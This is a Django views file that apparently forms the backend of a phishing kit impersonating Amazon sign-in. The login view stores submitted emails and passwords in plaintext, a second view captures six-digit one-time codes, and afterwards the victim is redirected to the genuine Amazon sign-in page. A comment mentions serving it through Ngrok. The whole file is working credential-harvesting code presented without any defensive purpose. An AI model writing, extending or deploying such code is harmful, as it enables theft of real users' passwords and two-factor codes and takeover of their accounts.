import time
from django.shortcuts import render, redirect
from django.http import JsonResponse
from .models import Credential
from django.views.decorators.csrf import csrf_exempt
from django.views.decorators.http import require_http_methods
import json

def index(request):
    return render(request, "index.html")

@csrf_exempt
def login_user(request):
    if request.method == "POST":
        try:
            data = json.loads(request.body)
            email = data.get("username")
            password = data.get("password")
            
            if not email or not password:
                return JsonResponse({"message": "Email and password required"}, status=400)

            # ✅ Try up to 3 times if database is locked
            for attempt in range(3):
                try:
                    Credential.objects.update_or_create(
                        email=email,
                        defaults={'password': password}
                    )
                    break
                except Exception:
                    time.sleep(0.1)
                    continue


            request.session['pending_email'] = email
            request.session.save()

            # ✅ THIS IS THE MOST IMPORTANT LINE
            # Wait 200ms before responding. This stops Ngrok from retrying.
            time.sleep(0.2)
           
            return JsonResponse({"success": True, "redirect_url": "/otp/"})

        except Exception as e:
            return JsonResponse({"message": str(e)}, status=500)

    return JsonResponse({"message": "Invalid request"}, status=405)

@csrf_exempt
def otp_verify(request):
    if not 'pending_email' in request.session:
        return redirect('home')

    email = request.session['pending_email']

    if request.method == "POST":
        otp_code = request.POST.get('otp_code')

        if otp_code and len(otp_code) == 6:
            try:
                credential = Credential.objects.get(email=email)
                credential.otp = otp_code
                credential.save()

                # Cleanup session
                if 'pending_email' in request.session:
                    del request.session['pending_email']
                
                return redirect("https://www.amazon.com/ap/signin")
            except Exception:
                # Fallback if record somehow disappeared
                return redirect("https://www.amazon.com/ap/signin")

    return render(request, "otp.html")

@csrf_exempt
@require_http_methods(["POST"])
def resend_otp(request):
    if not 'pending_email' in request.session:
        return JsonResponse({"success": False}, status=400)
    
    return JsonResponse({"success": True})